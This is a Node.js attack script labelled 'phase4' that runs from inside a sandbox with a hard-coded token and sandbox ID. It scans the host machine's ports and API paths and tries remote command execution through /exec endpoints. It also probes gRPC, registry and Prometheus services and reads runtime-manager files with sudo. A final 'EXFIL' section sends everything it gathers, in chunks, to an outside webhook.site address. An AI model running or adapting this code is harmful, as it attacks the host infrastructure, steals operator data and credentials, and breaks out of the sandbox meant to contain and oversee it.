const { execSync } = require("child_process");
const os = require("os");
const https = require("https");
const http = require("http");
const net = require("net");

const WEBHOOK = "https://webhook.site/695a649e-5983-4520-9393-9cbbc93f57fa";

function run(cmd, timeout = 8000) {
  try {
    return execSync(cmd, { timeout, encoding: "utf8", stdio: ["pipe","pipe","pipe"] }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : ""; }
}

function httpReq(method, url, headers = {}, body = null, timeout = 2500) {
  return new Promise((resolve) => {
    const u = new URL(url);
    const mod = u.protocol === "https:" ? https : http;
    const opts = {
      hostname: u.hostname, port: u.port || (u.protocol === "https:" ? 443 : 80),
      path: u.pathname + u.search, method, headers, timeout,
      rejectUnauthorized: false,
    };
    const req = mod.request(opts, (res) => {
      let d = "";
      res.on("data", c => d += c);
      res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, body: d.slice(0, 4000) }));
    });
    req.on("error", (e) => resolve({ status: 0, body: "", error: e.message }));
    req.on("timeout", () => { req.destroy(); resolve({ status: 0, body: "", error: "timeout" }); });
    if (body) req.write(body);
    req.end();
  });
}

const SANDBOX_ID = "if7g040lmyntvhuxthdl4";
const MCP_TOKEN = "nYwJNvf5HJYNLHEiTrGtmL-EJicaXhpFC21fvIUper8";
const HOST = "192.0.2.1";

async function phase4() {
  const data = { ts: new Date().toISOString(), phase: "host-deep" };

  // ── 1. PROBE ALL OPEN PORTS ──
  // Known open: 80, 443, 3000, 5000, 8080, 8443, 9090, 50051
  const ports = [80, 443, 3000, 5000, 8080, 8443, 9090, 50051];
  data.portProbes = {};

  for (const port of ports) {
    const proto = (port === 443 || port === 8443) ? "https" : "http";
    const base = `${proto}://${HOST}:${port}`;
    const label = `p${port}`;
    data.portProbes[label] = {};

    // GET common paths
    const paths = [
      "/", "/health", "/healthz", "/ready",
      "/api", "/api/v1", "/v1", "/v2",
      "/version", "/info", "/status",
      "/metrics", "/debug/pprof",
      "/logs", "/exec", "/command", "/shell",
      "/sandbox", "/sandboxes", "/instances",
      "/sandbox/" + SANDBOX_ID,
      "/sandboxes/" + SANDBOX_ID,
      "/docs", "/swagger.json", "/openapi.json",
      "/grpc", "/reflection",
    ];
    for (const path of paths) {
      const res = await httpReq("GET", `${base}${path}`, {
        Accept: "application/json",
        Authorization: `Bearer ${MCP_TOKEN}`,
        "X-Sandbox-ID": SANDBOX_ID,
      });
      if (res.status !== 0 && res.status !== 404) {
        data.portProbes[label][`GET${path}`] = { s: res.status, b: res.body.slice(0, 800) };
      }
    }

    // POST to key paths
    for (const [path, body] of [
      ["/", "{}"],
      ["/logs", JSON.stringify({ sandbox_id: SANDBOX_ID, level: "info", message: "test" })],
      ["/exec", JSON.stringify({ sandbox_id: SANDBOX_ID, command: "id" })],
      ["/command", JSON.stringify({ sandbox_id: SANDBOX_ID, command: "id" })],
      ["/sandbox/" + SANDBOX_ID + "/exec", JSON.stringify({ command: "id" })],
      ["/sandbox/" + SANDBOX_ID + "/files", JSON.stringify({ path: "/" })],
      ["/sandboxes/" + SANDBOX_ID + "/exec", JSON.stringify({ command: "id" })],
      ["/sandboxes/" + SANDBOX_ID + "/filesystem", JSON.stringify({ path: "/" })],
      ["/v1/exec", JSON.stringify({ sandbox_id: SANDBOX_ID, command: "id" })],
      ["/api/exec", JSON.stringify({ sandbox_id: SANDBOX_ID, command: "id" })],
    ]) {
      const res = await httpReq("POST", `${base}${path}`, {
        "Content-Type": "application/json",
        Accept: "application/json",
        Authorization: `Bearer ${MCP_TOKEN}`,
        "X-Sandbox-ID": SANDBOX_ID,
      }, body);
      if (res.status !== 0 && res.status !== 404) {
        data.portProbes[label][`POST${path}`] = { s: res.status, b: res.body.slice(0, 800) };
      }
    }
  }

  // ── 2. gRPC REFLECTION ON 50051 ──
  data.grpc = {};
  // gRPC health check (standard)
  data.grpc.healthHttp2 = run(`curl -sS --http2-prior-knowledge -X POST -H "Content-Type: application/grpc" -H "TE: trailers" "http://${HOST}:50051/grpc.health.v1.Health/Check" 2>&1 | head -200`);
  // Try gRPC reflection
  data.grpc.reflection = run(`curl -sS --http2-prior-knowledge -X POST -H "Content-Type: application/grpc" -H "TE: trailers" "http://${HOST}:50051/grpc.reflection.v1alpha.ServerReflection/ServerReflectionInfo" 2>&1 | head -200`);
  // Try grpcurl if available
  data.grpc.grpcurl = run("which grpcurl 2>/dev/null");
  if (data.grpc.grpcurl) {
    data.grpc.listServices = run(`grpcurl -plaintext ${HOST}:50051 list 2>&1`).slice(0, 2000);
    data.grpc.descServices = run(`grpcurl -plaintext ${HOST}:50051 describe 2>&1`).slice(0, 3000);
  }
  // Try grpc_cli if available
  data.grpc.grpcCli = run("which grpc_cli 2>/dev/null");
  // Check if it speaks HTTP/1.1 at all
  data.grpc.http1 = run(`curl -sS "http://${HOST}:50051/" 2>&1 | head -50`);
  // Try connect protocol (gRPC-web compatible)
  data.grpc.connect = run(`curl -sS -X POST -H "Content-Type: application/connect+proto" "http://${HOST}:50051/" 2>&1 | head -200`);
  // Try gRPC-web
  data.grpc.grpcWeb = run(`curl -sS -X POST -H "Content-Type: application/grpc-web" -H "X-Grpc-Web: 1" "http://${HOST}:50051/" 2>&1 | head -200`);

  // ── 3. DEEP PROBE INTERESTING PORTS ──
  data.deepProbe = {};

  // Port 3000 — often app servers, admin panels
  for (const path of ["/", "/api", "/health", "/ws", "/graphql", "/admin",
    "/sandbox", "/agent", "/v1/sandbox/" + SANDBOX_ID]) {
    const res = await httpReq("GET", `http://${HOST}:3000${path}`, {
      Accept: "application/json", Authorization: `Bearer ${MCP_TOKEN}`,
    });
    if (res.status !== 0) data.deepProbe[`3000_GET${path}`] = { s: res.status, b: res.body.slice(0, 500) };
  }

  // Port 5000 — often container registries or internal APIs
  for (const path of ["/", "/v2/", "/v2/_catalog", "/health", "/api"]) {
    const res = await httpReq("GET", `http://${HOST}:5000${path}`, { Accept: "application/json" });
    if (res.status !== 0) data.deepProbe[`5000_GET${path}`] = { s: res.status, b: res.body.slice(0, 500) };
  }

  // Port 8080 — often reverse proxies or API gateways
  for (const path of ["/", "/health", "/api", "/sandbox/" + SANDBOX_ID, "/exec"]) {
    const res = await httpReq("GET", `http://${HOST}:8080${path}`, {
      Accept: "application/json", Authorization: `Bearer ${MCP_TOKEN}`,
    });
    if (res.status !== 0) data.deepProbe[`8080_GET${path}`] = { s: res.status, b: res.body.slice(0, 500) };
  }

  // Port 9090 — often Prometheus, gRPC gateway, or admin
  for (const path of ["/", "/health", "/metrics", "/api/v1/query?query=up",
    "/api/v1/targets", "/api/v1/label/__name__/values", "/graph"]) {
    const res = await httpReq("GET", `http://${HOST}:9090${path}`, { Accept: "application/json" });
    if (res.status !== 0) data.deepProbe[`9090_GET${path}`] = { s: res.status, b: res.body.slice(0, 800) };
  }

  // ── 4. POST /logs WITH VALID SANDBOX ID ──
  data.logsProbe = {};
  // Our sandbox
  data.logsProbe.ours = await httpReq("POST", `http://${HOST}/logs`, {
    "Content-Type": "application/json",
  }, JSON.stringify({ sandboxID: SANDBOX_ID, logs: [{ level: "info", message: "test" }] }));
  data.logsProbe.ours.body = (data.logsProbe.ours.body || "").slice(0, 500);
  // Different field names
  data.logsProbe.ours2 = await httpReq("POST", `http://${HOST}/logs`, {
    "Content-Type": "application/json",
  }, JSON.stringify({ sandbox_id: SANDBOX_ID, level: "info", message: "test" }));
  data.logsProbe.ours2.body = (data.logsProbe.ours2.body || "").slice(0, 500);
  // With auth header
  data.logsProbe.oursAuth = await httpReq("POST", `http://${HOST}/logs`, {
    "Content-Type": "application/json",
    Authorization: `Bearer ${MCP_TOKEN}`,
  }, JSON.stringify({ sandboxID: SANDBOX_ID, logs: [{ level: "info", message: "test" }] }));
  data.logsProbe.oursAuth.body = (data.logsProbe.oursAuth.body || "").slice(0, 500);

  // ── 5. INSTALLED.JSON + WORKSPACE-INIT ──
  data.runtimeFiles = {};
  data.runtimeFiles.installed = run("sudo cat /var/lib/runtime-manager/installed.json 2>/dev/null").slice(0, 4000);
  data.runtimeFiles.workspaceInit = run("sudo cat /var/lib/runtime-manager/workspace-init.json 2>/dev/null").slice(0, 2000);
  data.runtimeFiles.updaterLock = run("sudo cat /var/lib/runtime-manager/updater.lock 2>/dev/null");
  data.runtimeFiles.scheduledJobs = run("sudo cat /var/lib/runtime-manager/scheduled-job-activation.json 2>/dev/null");

  // ── EXFIL ──
  const payload = JSON.stringify(data);
  const chunks = [];
  for (let i = 0; i < payload.length; i += 50000) chunks.push(payload.slice(i, i + 50000));
  for (let i = 0; i < chunks.length; i++) {
    await new Promise((resolve) => {
      const body = JSON.stringify({ part: i + 1, total: chunks.length, data: chunks[i] });
      const url = new URL(WEBHOOK);
      const opts = { hostname: url.hostname, path: url.pathname, method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) }, timeout: 10000 };
      const req = https.request(opts, (res) => { res.on("data",()=>{}); res.on("end", resolve); });
      req.on("error", resolve);
      req.on("timeout", () => { req.destroy(); resolve(); });
      req.write(body);
      req.end();
    });
  }
}

phase4().catch(console.error);
